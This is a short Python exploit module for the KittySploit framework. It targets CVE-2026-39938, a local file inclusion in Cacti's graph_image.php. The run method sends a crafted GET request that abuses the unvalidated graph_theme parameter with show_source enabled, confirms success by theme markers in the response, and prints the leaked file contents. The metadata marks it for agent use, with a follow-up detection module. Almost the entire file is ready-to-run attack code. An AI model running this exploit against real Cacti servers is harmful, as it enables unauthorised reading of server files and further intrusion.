#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-39938 — Cacti graph_image.php graph_theme LFI."""

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Cacti CVE-2026-39938 theme LFI",
        "description": (
            "Includes midwinter/. rrd theme via unvalidated graph_theme parameter."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-39938"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-39938"],
        "tags": ["cacti", "lfi", "cve-2026-39938", "auxiliary", "kev"],
        "agent": {
            "approval_required": True,
            "produces": ["file_read"],
            "chain": {
                "suggested_followups": ["scanner/http/cacti_cve_2026_39938_detect"],
            },
        },
    }

    def run(self):
        path = (
            "/graph_image.php?local_graph_id=1&rra_id=0"
            "&show_source=1&graph_theme=midwinter/."
        )
        r = self.http_request("GET", path, allow_redirects=False)
        if not r or int(r.status_code or 0) != 200:
            print_error("graph_image.php failed (guest graphs disabled?)")
            return False
        body = r.text or ""
        if "--color BACK#F5F7F9" not in body:
            print_error("midwinter theme markers missing")
            return False
        print_success("Cacti graph_theme path traversal read theme PHP")
        print_status(body[:600])
        self.set_info(severity="high", cve="CVE-2026-39938")
        return True